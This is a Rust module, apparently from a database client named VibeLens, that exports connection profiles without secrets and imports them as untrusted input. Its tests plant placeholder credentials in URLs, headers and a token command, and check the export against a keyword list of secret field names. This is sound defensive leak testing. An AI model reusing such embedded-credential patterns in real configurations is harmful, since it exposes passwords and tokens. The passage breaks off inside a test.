//! VibeLens's own connection file: export connections to hand to a teammate or move to another
//! machine, and read such a file back.
//!
//! ```json
//! {
//!   "format": "vibelens-connections",
//!   "version": 1,
//!   "exportedAt": "2026-12-20T10:00:00Z",
//!   "connections": [ { "name": "orders", "engine": "postgres", "host": "...", ... } ]
//! }
//! ```
//!
//! Each connection is a [`SharedConnection`]: the settings of a profile and nothing else.
//!
//! **No secret is written.** [`export`] is given profiles only, never a vault, so nothing kept in
//! the keychain can reach the file. What a profile itself holds is decided field by field in
//! [`SharedConnection::from_profile`], which destructures the profile without `..`: a field added
//! to [`ConnectionProfile`] later does not compile until someone decides whether it is shared.
//!
//! | Withheld                         | Why                                                        |
//! |----------------------------------|------------------------------------------------------------|
//! | `id`                             | names the profile's keychain entries; the importer makes a new one |
//! | `createdAt`, `updatedAt`         | belong to the machine that made the profile                |
//! | pinned SSH host key              | the importing user checks the key the server presents      |
//! | access-token command             | a shell command can embed a secret, and one read from a file would run on connect. Only the stock Azure CLI command is kept |
//! | credentials inside a health URL  | `user:password@` in a pg-proxy health URL                  |
//!
//! A profile that fails [`crate::cleartext::check_profile`] (a credential-looking header, a
//! password inside a catalog URI: possible only in a hand-edited `profiles.json`) is left out
//! whole and reported.
//!
//! Kept on purpose, because they identify rather than authenticate: user names, AWS profile
//! names, SSO start URLs, account ids and role names, Secrets Manager ARNs, OAuth2 client ids,
//! and paths to key and certificate files (which only mean something on the exporting machine;
//! the UI says so).
//!
//! **Reading** treats the file as untrusted: the format name and version are checked first,
//! unknown top-level fields are refused, sizes and counts are capped, every connection is
//! validated on its own (one bad entry is skipped, not the file), personal-data masking is
//! always on, AI access is never wider than schema-only, and no command or host-key pin is
//! taken from the file.

use chrono::{DateTime, Utc};
use serde::{Deserialize, Serialize};

use super::{AZURE_PG_TOKEN_COMMAND, ImportCandidate, ImportSource, SkippedEntry, normalise_color};
use crate::error::Result;
use crate::model::*;

pub const FORMAT: &str = "vibelens-connections";
/// The version this build writes, and the only one it reads.
pub const VERSION: u32 = 1;

/// A connections file is a few hundred bytes per connection; anything near this is not one.
const MAX_TEXT_BYTES: usize = 2 * 1024 * 1024;
const MAX_CONNECTIONS: usize = 500;
const MAX_NAME_CHARS: usize = 200;
/// Longest single string anywhere in a connection (URIs, ARNs, paths, Spark settings).
const MAX_STRING_CHARS: usize = 2048;
/// Most strings and map entries in one connection (headers and Spark settings are the only
/// open-ended parts).
const MAX_VALUES_PER_CONNECTION: usize = 400;

/// One connection as it is written to the file. See the module docs for what is left out.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct SharedConnection {
    pub name: String,
    pub engine: EngineKind,
    pub host: String,
    pub port: u16,
    #[serde(default)]
    pub database: Option<String>,
    pub auth: AuthMethod,
    #[serde(default)]
    pub tls: TlsConfig,
    #[serde(default)]
    pub tunnel: Option<TunnelConfig>,
    #[serde(default)]
    pub environment: Environment,
    #[serde(default)]
    pub ai_data_access: AiDataAccess,
    #[serde(default)]
    pub pii_masking: PiiMasking,
    #[serde(default)]
    pub color: Option<String>,
    #[serde(default)]
    pub pg: PgOptions,
    #[serde(default)]
    pub valkey: ValkeyOptions,
    #[serde(default)]
    pub iceberg: Option<IcebergOptions>,
    #[serde(default)]
    pub redshift: Option<RedshiftOptions>,
    #[serde(default)]
    pub mysql: MysqlOptions,
    /// The sidebar folder: a label, so a shared set of connections arrives organised.
    #[serde(default)]
    pub folder: Option<String>,
}

#[derive(Serialize)]
#[serde(rename_all = "camelCase")]
struct FileOut<'a> {
    format: &'static str,
    version: u32,
    exported_at: DateTime<Utc>,
    connections: &'a [SharedConnection],
}

/// Read before anything else, so a file of another kind or version gets a clear answer.
#[derive(Deserialize)]
struct Head {
    format: Option<String>,
    version: Option<u64>,
}

#[derive(Deserialize)]
#[serde(rename_all = "camelCase", deny_unknown_fields)]
struct FileIn {
    #[allow(dead_code)]
    format: String,
    #[allow(dead_code)]
    version: u32,
    #[allow(dead_code)]
    #[serde(default)]
    exported_at: Option<String>,
    connections: Vec<serde_json::Value>,
}

/// What [`export`] produced.
#[derive(Debug, Clone)]
pub struct Exported {
    /// The file contents (pretty JSON, trailing newline).
    pub bytes: Vec<u8>,
    /// A name to suggest for the file: `vibelens-connections-<date>.json`.
    pub file_name: String,
    /// Names of the connections written, in order.
    pub names: Vec<String>,
    /// Connections left out, with the reason.
    pub left_out: Vec<SkippedEntry>,
}

/// `user:password@` (or just `user@`) inside a URL: a place a credential can hide in a field
/// that is otherwise an address.
fn url_has_credentials(text: &str) -> bool {
    url::Url::parse(text.trim()).is_ok_and(|u| !u.username().is_empty() || u.password().is_some())
}

fn without_url_credentials(url: Option<String>) -> Option<String> {
    url.filter(|u| !url_has_credentials(u))
}

/// The command is kept only when it is exactly the stock Azure CLI one the importer itself
/// writes: any other command may embed a secret, and must not be run because a file said so.
fn shareable_command(command: Option<String>) -> Option<String> {
    command.filter(|c| c.trim() == AZURE_PG_TOKEN_COMMAND)
}

fn shareable_auth(auth: AuthMethod) -> AuthMethod {
    match auth {
        AuthMethod::AccessToken { username, command } => AuthMethod::AccessToken {
            username,
            command: shareable_command(command),
        },
        // Identifiers only: user names, ARNs, cache names, AWS identities.
        a @ (AuthMethod::None
        | AuthMethod::Password { .. }
        | AuthMethod::RdsIam { .. }
        | AuthMethod::SecretsManager { .. }
        | AuthMethod::ElastiCacheIam { .. }) => a,
    }
}

fn shareable_tunnel(tunnel: Option<TunnelConfig>) -> Option<TunnelConfig> {
    tunnel.map(|t| match t {
        TunnelConfig::Ssh {
            host,
            port,
            username,
            auth,
            known_host_fingerprint: _,
        } => TunnelConfig::Ssh {
            host,
            port,
            username,
            auth,
            known_host_fingerprint: None,
        },
    })
}

fn shareable_redshift(redshift: Option<RedshiftOptions>) -> Option<RedshiftOptions> {
    redshift.map(|mut o| {
        if let RedshiftAuth::EntraBrowser {
            pgproxy: Some(proxy),
            ..
        } = &mut o.auth
        {
            proxy.health_url = without_url_credentials(proxy.health_url.take());
        }
        o
    })
}

impl SharedConnection {
    /// The shareable part of `profile`. Every field is named: adding one to
    /// [`ConnectionProfile`] fails to compile here until it is kept or withheld on purpose.
    pub fn from_profile(profile: ConnectionProfile) -> Self {
        let ConnectionProfile {
            id: _,
            name,
            engine,
            host,
            port,
            database,
            auth,
            tls,
            tunnel,
            environment,
            ai_data_access,
            pii_masking,
            color,
            mut pg,
            valkey,
            created_at: _,
            updated_at: _,
            iceberg,
            redshift,
            mysql,
            folder,
        } = profile;
        if let Some(proxy) = pg.pgproxy.as_mut() {
            proxy.health_url = without_url_credentials(proxy.health_url.take());
        }
        Self {
            name,
            engine,
            host,
            port,
            database,
            auth: shareable_auth(auth),
            tls,
            tunnel: shareable_tunnel(tunnel),
            environment,
            ai_data_access,
            pii_masking,
            color,
            pg,
            valkey,
            iceberg,
            redshift: shareable_redshift(redshift),
            mysql,
            folder,
        }
    }

    /// A new profile (fresh id, no timestamps) from an entry of an untrusted file, with what
    /// was tightened on the way.
    fn into_profile(self) -> (ConnectionProfile, Vec<String>) {
        let mut warnings = Vec::new();
        let Self {
            name,
            engine,
            host,
            port,
            database,
            auth,
            tls,
            tunnel,
            environment,
            ai_data_access,
            pii_masking,
            color,
            mut pg,
            valkey,
            iceberg,
            redshift,
            mysql,
            folder,
        } = self;

        // Turning masking off is a confirmed, recorded action in the connection editor
        // (`masking::audit`); a file cannot do it.
        if pii_masking == PiiMasking::Off {
            warnings.push(
                "the file has personal-data masking off for this connection; it is imported \
                 with masking on. Turn it off in the connection editor if you need to"
                    .into(),
            );
        }
        // Same rule as every other import: the AI agent sees no row data until the user says so.
        let ai_data_access = match ai_data_access {
            AiDataAccess::None => AiDataAccess::None,
            AiDataAccess::SchemaOnly => AiDataAccess::SchemaOnly,
            AiDataAccess::ResultsWithApproval | AiDataAccess::Results => {
                warnings.push(
                    "the file lets the AI agent read results on this connection; it is \
                     imported with AI access schema only"
                        .into(),
                );
                AiDataAccess::SchemaOnly
            }
        };
        let auth = match auth {
            AuthMethod::AccessToken { username, command } => {
                let kept = shareable_command(command.clone());
                if kept.is_none() && command.is_some_and(|c| !c.trim().is_empty()) {
                    warnings.push(
                        "the file names a command that prints the access token; commands are \
                         not imported. Add it in the connection editor"
                            .into(),
                    );
                }
                AuthMethod::AccessToken {
                    username,
                    command: kept,
                }
            }
            other => other,
        };
        if let Some(proxy) = pg.pgproxy.as_mut() {
            proxy.health_url = without_url_credentials(proxy.health_url.take());
        }
        let profile = ConnectionProfile {
            id: uuid::Uuid::new_v4().to_string(),
            name: name.trim().to_string(),
            engine,
            host: host.trim().to_string(),
            port,
            database: database.filter(|d| !d.trim().is_empty()),
            auth,
            tls,
            tunnel: shareable_tunnel(tunnel),
            environment,
            ai_data_access,
            pii_masking: PiiMasking::Mask,
            color: normalise_color(color.as_deref()),
            pg,
            valkey,
            created_at: None,
            updated_at: None,
            iceberg,
            redshift: shareable_redshift(redshift),
            mysql,
            // Checked (length, control characters) when the profile is saved.
            folder,
        };
        let paths = machine_paths(&profile);
        if !paths.is_empty() {
            warnings.push(format!(
                "uses files from the machine it was exported on; check they exist here: {}",
                paths.join(", ")
            ));
        }
        (profile, warnings)
    }
}

/// Paths to key and certificate files a profile refers to. They are kept in an export, but
/// only mean something on the machine they were written on.
pub fn machine_paths(profile: &ConnectionProfile) -> Vec<String> {
    let mut paths: Vec<String> = Vec::new();
    let mut add = |p: Option<&String>| {
        if let Some(p) = p.filter(|p| !p.trim().is_empty())
            && !paths.contains(p)
        {
            paths.push(p.clone());
        }
    };
    add(profile.tls.ca_cert_path.as_ref());
    if let Some(TunnelConfig::Ssh {
        auth: SshAuth::PrivateKey { path },
        ..
    }) = &profile.tunnel
    {
        add(Some(path));
    }
    if let Some(o) = &profile.iceberg {
        match &o.query_engine {
            IcebergQueryEngine::Trino { ca_cert_path, .. }
            | IcebergQueryEngine::Spark { ca_cert_path, .. } => add(ca_cert_path.as_ref()),
            IcebergQueryEngine::Local | IcebergQueryEngine::Athena { .. } => {}
        }
    }
    if let Some(RedshiftOptions {
        auth:
            RedshiftAuth::EntraBrowser {
                pgproxy: Some(proxy),
                ..
            },
        ..
    }) = &profile.redshift
    {
        add(proxy.ca_cert_path.as_ref());
    }
    paths
}

/// Whether connecting needs a secret the file does not carry (it never carries any).
fn needs_secret(p: &ConnectionProfile) -> bool {
    let ssh = matches!(
        &p.tunnel,
        Some(TunnelConfig::Ssh {
            auth: SshAuth::Password,
            ..
        })
    );
    let iceberg = p.engine == EngineKind::Iceberg
        && p.iceberg.as_ref().is_some_and(|o| {
            let catalog = match &o.catalog {
                IcebergCatalog::Rest { auth, .. } => !matches!(auth, RestAuth::None),
                IcebergCatalog::Sql { .. }
                | IcebergCatalog::Glue { .. }
                | IcebergCatalog::S3Tables { .. }
                | IcebergCatalog::Hms { .. } => false,
            };
            let engine = match &o.query_engine {
                IcebergQueryEngine::Trino { auth, .. } | IcebergQueryEngine::Spark { auth, .. } => {
                    auth.uses_secret()
                }
                IcebergQueryEngine::Local | IcebergQueryEngine::Athena { .. } => false,
            };
            catalog || engine || matches!(o.storage, IcebergStorage::S3Static { .. })
        });
    let password = matches!(
        p.engine,
        EngineKind::Postgres | EngineKind::Valkey | EngineKind::Mysql
    ) && p.auth.uses_stored_password();
    password || ssh || iceberg
}

/// Serialises `profiles` as a connections file. A profile that holds something the profile
/// store would refuse (see the module docs) is left out and reported, never written.
///
/// Takes profiles only: there is no vault in reach, so no keychain secret can be written.
pub fn export(profiles: &[ConnectionProfile], now: DateTime<Utc>) -> Result<Exported> {
    let mut connections = Vec::new();
    let mut names = Vec::new();
    let mut left_out = Vec::new();
    for p in profiles {
        match crate::cleartext::check_profile(p) {
            Ok(()) => {
                names.push(p.name.clone());
                connections.push(SharedConnection::from_profile(p.clone()));
            }
            Err(e) => left_out.push(SkippedEntry {
                name: p.name.clone(),
                reason: format!("not exported: {e}"),
            }),
        }
    }
    let mut bytes = serde_json::to_vec_pretty(&FileOut {
        format: FORMAT,
        version: VERSION,
        exported_at: now,
        connections: &connections,
    })?;
    bytes.push(b'\n');
    Ok(Exported {
        bytes,
        file_name: format!("vibelens-connections-{}.json", now.format("%Y-%m-%d")),
        names,
        left_out,
    })
}

/// [`export`] stamped with the current time.
pub fn export_now(profiles: &[ConnectionProfile]) -> Result<Exported> {
    export(profiles, Utc::now())
}

/// Whether `text` claims to be a connections file (used by [`super::detect`]).
pub(crate) fn looks_like(text: &str) -> bool {
    text.trim_start().starts_with('{') && text.contains("\"vibelens-connections\"")
}

fn check_text(s: &str, seen: &mut usize) -> std::result::Result<(), String> {
    *seen += 1;
    if *seen > MAX_VALUES_PER_CONNECTION {
        return Err("has too many settings".to_string());
    }
    if s.chars().count() > MAX_STRING_CHARS {
        return Err(format!(
            "has a value longer than {MAX_STRING_CHARS} characters"
        ));
    }
    if s.chars().any(char::is_control) {
        return Err("has a value with control characters in it".to_string());
    }
    Ok(())
}

/// Counts and length-checks every string and key in one connection.
fn check_sizes(value: &serde_json::Value, seen: &mut usize) -> std::result::Result<(), String> {
    match value {
        serde_json::Value::String(s) => check_text(s, seen),
        serde_json::Value::Array(items) => {
            for v in items {
                check_sizes(v, seen)?;
            }
            Ok(())
        }
        serde_json::Value::Object(map) => {
            for (k, v) in map {
                check_text(k, seen)?;
                check_sizes(v, seen)?;
            }
            Ok(())
        }
        serde_json::Value::Null | serde_json::Value::Bool(_) | serde_json::Value::Number(_) => {
            Ok(())
        }
    }
}

/// A short, safe label for an entry that could not be read (its name, if it has a usable one).
fn entry_label(value: &serde_json::Value, index: usize) -> String {
    value
        .get("name")
        .and_then(|n| n.as_str())
        .map(|n| {
            n.chars()
                .filter(|c| !c.is_control())
                .take(60)
                .collect::<String>()
        })
        .filter(|n| !n.trim().is_empty())
        .unwrap_or_else(|| format!("connection {}", index + 1))
}

fn read_entry(
    value: serde_json::Value,
) -> std::result::Result<(ConnectionProfile, Vec<String>), String> {
    check_sizes(&value, &mut 0)?;
    let shared: SharedConnection =
        serde_json::from_value(value).map_err(|e| format!("is not a valid connection: {e}"))?;
    let name = shared.name.trim();
    if name.is_empty() {
        return Err("has no name".into());
    }
    if name.chars().count() > MAX_NAME_CHARS {
        return Err(format!(
            "has a name longer than {MAX_NAME_CHARS} characters"
        ));
    }
    let (mut profile, warnings) = shared.into_profile();
    profile.folder = normalise_folder(profile.folder.as_deref())?;
    // The same check the profile store makes on save, so nothing is offered that cannot be added.
    crate::cleartext::check_profile(&profile).map_err(|e| e.to_string())?;
    Ok((profile, warnings))
}

/// Parses a connections file. `Err` when the file as a whole is not usable (not this format,
/// a version this build does not know, too large); otherwise candidates, and the entries that
/// were skipped with the reason.
pub fn parse(
    text: &str,
    file: &str,
) -> std::result::Result<(Vec<ImportCandidate>, Vec<SkippedEntry>), String> {
    if text.len() > MAX_TEXT_BYTES {
        return Err("too large to be a VibeLens connections file".into());
    }
    let head: Head =
        serde_json::from_str(text).map_err(|e| format!("not a VibeLens connections file: {e}"))?;
    if head.format.as_deref() != Some(FORMAT) {
        return Err(format!(
            "not a VibeLens connections file (\"format\" is not \"{FORMAT}\")"
        ));
    }
    match head.version {
        Some(v) if v == u64::from(VERSION) => {}
        Some(v) => {
            return Err(format!(
                "this file is connections format version {v}; this VibeLens reads version \
                 {VERSION}. Update VibeLens, or export again from the same version"
            ));
        }
        None => return Err("the file does not say which format version it is".into()),
    }
    let parsed: FileIn = serde_json::from_str(text)
        .map_err(|e| format!("not a valid VibeLens connections file: {e}"))?;
    if parsed.connections.len() > MAX_CONNECTIONS {
        return Err(format!(
            "the file has {} connections; at most {MAX_CONNECTIONS} can be imported at once",
            parsed.connections.len()
        ));
    }
    let mut candidates = Vec::new();
    let mut skipped = Vec::new();
    for (i, value) in parsed.connections.into_iter().enumerate() {
        let label = entry_label(&value, i);
        match read_entry(value) {
            Ok((profile, warnings)) => {
                let needs_secret = needs_secret(&profile);
                candidates.push(ImportCandidate {
                    source: ImportSource::VibeLens,
                    source_file: file.to_string(),
                    group: None,
                    profile,
                    warnings,
                    needs_secret,
                    duplicate_of: None,
                });
            }
            Err(reason) => skipped.push(SkippedEntry {
                name: label,
                reason,
            }),
        }
    }
    Ok((candidates, skipped))
}

#[cfg(test)]
mod tests {
    use std::collections::BTreeMap;

    use super::*;

    /// Values that must never reach an exported file. Each is planted somewhere a secret could
    /// sit in a profile (the keychain is out of reach of `export` altogether).
    const SECRETS: &[&str] = &[
        "S3CR3T-token-in-command",
        "S3CR3T-health-url-password",
        "S3CR3T-redshift-health-password",
        "S3CR3T-authorization-header",
        "S3CR3T-catalog-uri-password",
        "S3CR3T-spark-conf-key",
        "S3CR3T-trino-url-password",
    ];
    const PIN: &str = "SHA256:AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA";

    fn aws(profile_name: &str) -> AwsTarget {
        AwsTarget {
            identity: AwsIdentity::Profile {
                profile_name: profile_name.into(),
            },
            region: "eu-west-1".into(),
        }
    }

    fn base(name: &str, engine: EngineKind) -> ConnectionProfile {
        ConnectionProfile {
            id: format!("id-of-{name}"),
            name: name.into(),
            engine,
            host: format!("{name}.db.example.com"),
            port: 5432,
            database: Some("app".into()),
            auth: AuthMethod::Password {
                username: format!("user-{name}"),
            },
            tls: TlsConfig::default(),
            tunnel: None,
            environment: Environment::Dev,
            ai_data_access: AiDataAccess::SchemaOnly,
            pii_masking: PiiMasking::Mask,
            color: None,
            pg: PgOptions::default(),
            valkey: ValkeyOptions::default(),
            created_at: Some(Utc::now()),
            updated_at: Some(Utc::now()),
            iceberg: None,
            redshift: None,
            mysql: MysqlOptions::default(),
            folder: None,
        }
    }

    fn iceberg(name: &str, options: IcebergOptions) -> ConnectionProfile {
        let mut p = base(name, EngineKind::Iceberg);
        p.host = String::new();
        p.port = 0;
        p.database = None;
        p.auth = AuthMethod::None;
        p.iceberg = Some(options);
        p
    }

    /// One profile per engine and secret-bearing option. The second list is the profiles that
    /// must be left out whole.
    fn every_kind() -> (Vec<ConnectionProfile>, Vec<&'static str>) {
        let mut all = Vec::new();

        // Postgres, password, SSH private key (passphrase in the keychain), pinned host key.
        let mut p = base("pg-password", EngineKind::Postgres);
        p.environment = Environment::Prod;
        p.folder = Some("Team Orders".into());
        p.pii_masking = PiiMasking::Off;
        p.ai_data_access = AiDataAccess::Results;
        p.tls.ca_cert_path = Some("/Users/someone/certs/corp-ca.pem".into());
        p.tunnel = Some(TunnelConfig::Ssh {
            host: "bastion.example.com".into(),
            port: 22,
            username: "jump-user".into(),
            auth: SshAuth::PrivateKey {
                path: "/Users/someone/.ssh/id_ed25519".into(),
            },
            known_host_fingerprint: Some(PIN.into()),
        });
        all.push(p);

        // Postgres behind pg-proxy, token from a command, SSH password.
        let mut p = base("pg-token-command", EngineKind::Postgres);
        p.auth = AuthMethod::AccessToken {
            username: "svc".into(),
            command: Some("echo S3CR3T-token-in-command".into()),
        };
        p.pg.pgproxy = Some(PgProxyOptions {
            mode: PgProxyMode::Shunt,
            health_url: Some("http://ops:S3CR3T-health-url-password@pgproxy.internal:8080".into()),
        });
        p.tunnel = Some(TunnelConfig::Ssh {
            host: "bastion.example.com".into(),
            port: 22,
            username: "jump-user".into(),
            auth: SshAuth::Password,
            known_host_fingerprint: None,
        });
        all.push(p);

        // Postgres, pasted token (in the keychain) and the stock Azure command.
        let mut p = base("pg-token-pasted", EngineKind::Postgres);
        p.auth = AuthMethod::AccessToken {
            username: "svc".into(),
            command: None,
        };
        all.push(p);
        let mut p = base("pg-azure", EngineKind::Postgres);
        p.auth = AuthMethod::AccessToken {
            username: "me@example.com".into(),
            command: Some(AZURE_PG_TOKEN_COMMAND.into()),
        };
        all.push(p);

        let mut p = base("pg-rds-iam", EngineKind::Postgres);
        p.auth = AuthMethod::RdsIam {
            username: "iam-user".into(),
            aws: aws("corp-sso-profile"),
        };
        all.push(p);

        let mut p = base("pg-secrets-manager", EngineKind::Postgres);
        p.auth = AuthMethod::SecretsManager {
            secret_arn: "arn:aws:secretsmanager:eu-west-1:111122223333:secret:orders-AbCdEf".into(),
            aws: AwsTarget {
                identity: AwsIdentity::Sso {
                    start_url: "https://corp.awsapps.com/start".into(),
                    sso_region: "eu-west-1".into(),
                    account_id: "111122223333".into(),
                    role_name: "DataReader".into(),
                },
                region: "eu-west-1".into(),
            },
        };
        all.push(p);

        let mut p = base("valkey-password", EngineKind::Valkey);
        p.port = 6379;
        p.database = None;
        all.push(p);
        let mut p = base("valkey-iam", EngineKind::Valkey);
        p.port = 6379;
        p.database = None;
        p.auth = AuthMethod::ElastiCacheIam {
            username: "cache-user".into(),
            cache_name: "orders-cache".into(),
            serverless: true,
            aws: aws("corp-sso-profile"),
        };
        all.push(p);

        let mut p = base("mysql-password", EngineKind::Mysql);
        p.port = 3306;
        all.push(p);
        let mut p = base("mysql-rds-iam", EngineKind::Mysql);
        p.port = 3306;
        p.auth = AuthMethod::RdsIam {
            username: "iam-user".into(),
            aws: aws("corp-sso-profile"),
        };
        all.push(p);

        // Iceberg: REST with an OAuth2 client secret, static S3 keys, Trino with a password.
        all.push(iceberg(
            "iceberg-rest-oauth",
            IcebergOptions {
                catalog: IcebergCatalog::Rest {
                    uri: "https://catalog.example.com/api".into(),
                    warehouse: Some("main".into()),
                    auth: RestAuth::OAuth2 {
                        client_id: "client-id-123".into(),
                        scope: Some("catalog".into()),
                        server_uri: Some("https://login.example.com/token".into()),
                    },
                    headers: BTreeMap::from([("x-tenant".to_string(), "analytics".to_string())]),
                },
                storage: IcebergStorage::S3Static {
                    endpoint: Some("https://minio.example.com".into()),
                    region: Some("us-east-1".into()),
                    path_style: true,
                },
                query_engine: IcebergQueryEngine::Trino {
                    url: "https://trino.example.com:8443".into(),
                    catalog: "lake".into(),
                    user: "trino-user".into(),
                    auth: HttpEngineAuth::Basic {
                        username: "trino-user".into(),
                    },
                    ca_cert_path: Some("/Users/someone/certs/trino-ca.pem".into()),
                },
                default_namespace: Some("analytics".into()),
            },
        ));
        // Iceberg: REST bearer token, Spark through Livy with a bearer token.
        all.push(iceberg(
            "iceberg-rest-bearer",
            IcebergOptions {
                catalog: IcebergCatalog::Rest {
                    uri: "https://catalog.example.com/api".into(),
                    warehouse: None,
                    auth: RestAuth::Bearer,
                    headers: BTreeMap::new(),
                },
                storage: IcebergStorage::Auto,
                query_engine: IcebergQueryEngine::Spark {
                    url: "https://livy.example.com:8998".into(),
                    catalog: "lake".into(),
                    auth: HttpEngineAuth::Bearer,
                    ca_cert_path: None,
                    proxy_user: Some("etl".into()),
                    session_conf: BTreeMap::from([(
                        "spark.sql.shuffle.partitions".to_string(),
                        "64".to_string(),
                    )]),
                    session_start_timeout_secs: None,
                },
                default_namespace: None,
            },
        ));
        // Iceberg: SQL catalog (database password in the keychain), Glue with Athena.
        all.push(iceberg(
            "iceberg-sql",
            IcebergOptions {
                catalog: IcebergCatalog::Sql {
                    uri: "postgres://catalog-user@catalog.example.com/iceberg".into(),
                    warehouse: "s3://lake/warehouse".into(),
                    catalog_name: "lake".into(),
                },
                storage: IcebergStorage::S3 {
                    aws: Some(aws("lake-profile")),
                    endpoint: None,
                    region: None,
                    path_style: false,
                },
                query_engine: IcebergQueryEngine::Local,
                default_namespace: None,
            },
        ));
        all.push(iceberg(
            "iceberg-glue-athena",
            IcebergOptions {
                catalog: IcebergCatalog::Glue {
                    aws: aws("lake-profile"),
                    catalog_id: None,
                    warehouse: None,
                },
                storage: IcebergStorage::Auto,
                query_engine: IcebergQueryEngine::Athena {
                    workgroup: "primary".into(),
                    output_location: Some("s3://athena-results/x/".into()),
                    aws: None,
                },
                default_namespace: None,
            },
        ));

        // Redshift: every auth kind.
        let redshift = |name: &str, auth: RedshiftAuth| {
            let mut p = base(name, EngineKind::Redshift);
            p.host = String::new();
            p.port = 0;
            p.database = None;
            p.auth = AuthMethod::None;
            p.redshift = Some(RedshiftOptions {
                target: RedshiftTarget::Provisioned {
                    cluster_identifier: "analytics-cluster".into(),
                },
                database: "dev".into(),
                aws: aws("corp-sso-profile"),
                auth,
            });
            p
        };
        all.push(redshift("redshift-iam", RedshiftAuth::IamIdentity));
        all.push(redshift(
            "redshift-db-user",
            RedshiftAuth::DbUser {
                db_user: "report_user".into(),
            },
        ));
        all.push(redshift(
            "redshift-secret",
            RedshiftAuth::Secret {
                secret_arn: "arn:aws:secretsmanager:eu-west-1:111122223333:secret:rs-AbCdEf".into(),
            },
        ));
        all.push(redshift(
            "redshift-entra",
            RedshiftAuth::EntraBrowser {
                host: "analytics.abc123.eu-west-1.redshift.amazonaws.com".into(),
                port: 5439,
                tenant_id: "11111111-2222-3333-4444-555555555555".into(),
                client_id: "66666666-7777-8888-9999-000000000000".into(),
                scope: "api://66666666-7777-8888-9999-000000000000/jdbc_login".into(),
                listen_port: 7890,
                pgproxy: Some(RedshiftProxyOptions {
                    token_login: true,
                    health_url: Some("https://pgproxy.internal:8080".into()),
                    ca_cert_path: Some(
                        // Redshift requires an absolute path, and what is absolute differs by OS.
                        if cfg!(windows) {
                            r"C:\certs\proxy-ca.pem"
                        } else {
                            "/Users/someone/certs/proxy-ca.pem"
                        }
                        .into(),
                    ),
                }),
            },
        ));

        // What only a hand-edited profiles.json can hold: the store refuses these on save.
        let mut left_out = Vec::new();
        let rest = |headers: BTreeMap<String, String>| IcebergOptions {
            catalog: IcebergCatalog::Rest {
                uri: "https://catalog.example.com/api".into(),
                warehouse: None,
                auth: RestAuth::None,
                headers,
            },
            storage: IcebergStorage::Auto,
            query_engine: IcebergQueryEngine::Local,
            default_namespace: None,
        };
        all.push(iceberg(
            "edited-credential-header",
            rest(BTreeMap::from([(
                "Authorization".to_string(),
                "Bearer S3CR3T-authorization-header".to_string(),
            )])),
        ));
        left_out.push("edited-credential-header");
        all.push(iceberg(
            "edited-uri-password",
            IcebergOptions {
                catalog: IcebergCatalog::Sql {
                    uri: "postgres://u:S3CR3T-catalog-uri-password@catalog.example.com/iceberg"
                        .into(),
                    warehouse: "s3://lake/warehouse".into(),
                    catalog_name: "lake".into(),
                },
                storage: IcebergStorage::Auto,
                query_engine: IcebergQueryEngine::Local,
                default_namespace: None,
            },
        ));
        left_out.push("edited-uri-password");
        let mut spark = rest(BTreeMap::new());
        spark.query_engine = IcebergQueryEngine::Spark {
            url: "https://livy.example.com:8998".into(),
            catalog: "lake".into(),
            auth: HttpEngineAuth::None,
            ca_cert_path: None,
            proxy_user: None,
            session_conf: BTreeMap::from([(
                "spark.hadoop.fs.s3a.secret.key".to_string(),
                "S3CR3T-spark-conf-key".to_string(),
            )]),
            session_start_timeout_secs: None,
        };
        let mut edited = all
            .iter()
            .find(|p| p.name == "redshift-entra")
            .cloned()
            .unwrap();
        edited.name = "edited-redshift-health".into();
        if let Some(RedshiftOptions {
            auth:
                RedshiftAuth::EntraBrowser {
                    pgproxy: Some(proxy),
                    ..
                },
            ..
        }) = edited.redshift.as_mut()
        {
            proxy.health_url =
                Some("https://ops:S3CR3T-redshift-health-password@pgproxy.internal:8080".into());
        }
        all.push(edited);
        left_out.push("edited-redshift-health");
        all.push(iceberg("edited-spark-secret", spark));
        left_out.push("edited-spark-secret");
        let mut trino = rest(BTreeMap::new());
        trino.query_engine = IcebergQueryEngine::Trino {
            url: "https://u:S3CR3T-trino-url-password@trino.example.com:8443".into(),
            catalog: "lake".into(),
            user: "u".into(),
            auth: HttpEngineAuth::None,
            ca_cert_path: None,
        };
        all.push(iceberg("edited-trino-url", trino));
        left_out.push("edited-trino-url");

        (all, left_out)
    }

    #[test]
    fn export_writes_no_secret_and_keeps_what_only_identifies() {
        let (profiles, must_leave_out) = every_kind();
        let out = export(&profiles, Utc::now()).unwrap();
        let text = String::from_utf8(out.bytes.clone()).unwrap();

        for secret in SECRETS {
            assert!(!text.contains(secret), "{secret} was written:\n{text}");
        }
        // Nothing that names a keychain entry or belongs to this machine's trust decisions.
        for p in &profiles {
            assert!(!text.contains(&p.id), "profile id {} was written", p.id);
        }
        for absent in ["profile:", "\"id\"", PIN, "createdAt", "updatedAt", "echo "] {
            assert!(!text.contains(absent), "{absent} was written:\n{text}");
        }
        // No field name that could hold a secret exists in the format at all.
        let lower = text.to_ascii_lowercase();
        for field in [
            "password\":",
            "passphrase",
            "secret\":",
            "token\":",
            "privatekey\":",
            "accesskey",
        ] {
            assert!(
                !lower.contains(field),
                "a field like {field} was written:\n{text}"
            );
        }

        let left_out: Vec<&str> = out.left_out.iter().map(|s| s.name.as_str()).collect();
        assert_eq!(left_out, must_leave_out);
        assert_eq!(out.names.len(), profiles.len() - must_leave_out.len());
        for name in &must_leave_out {
            assert!(!text.contains(name), "{name} should be left out whole");
        }

        // Identifiers are kept on purpose.
        for kept in [
            "user-pg-password",
            "jump-user",
            "corp-sso-profile",
            "/Users/someone/.ssh/id_ed25519",
            "/Users/someone/certs/corp-ca.pem",
            "arn:aws:secretsmanager:eu-west-1:111122223333:secret:orders-AbCdEf",
            "https://corp.awsapps.com/start",
            "client-id-123",
            "report_user",
            AZURE_PG_TOKEN_COMMAND,
        ] {
            assert!(text.contains(kept), "{kept} should be kept:\n{text}");
        }

        let v: serde_json::Value = serde_json::from_str(&text).unwrap();
        assert_eq!(v["format"], FORMAT);
        assert_eq!(v["version"], VERSION);
        let mut keys: Vec<&String> = v.as_object().unwrap().keys().collect();
        keys.sort();
        assert_eq!(keys, ["connections", "exportedAt", "format", "version"]);
    }

    #[test]
    fn round_trip_keeps_settings_and_tightens_what_a_file_may_not_loosen() {
        let (profiles, must_leave_out) = every_kind();
        let out = export(&profiles, Utc::now()).unwrap();
        let text = String::from_utf8(out.bytes).unwrap();
        let (candidates, skipped) = parse(&text, "team.json").unwrap();
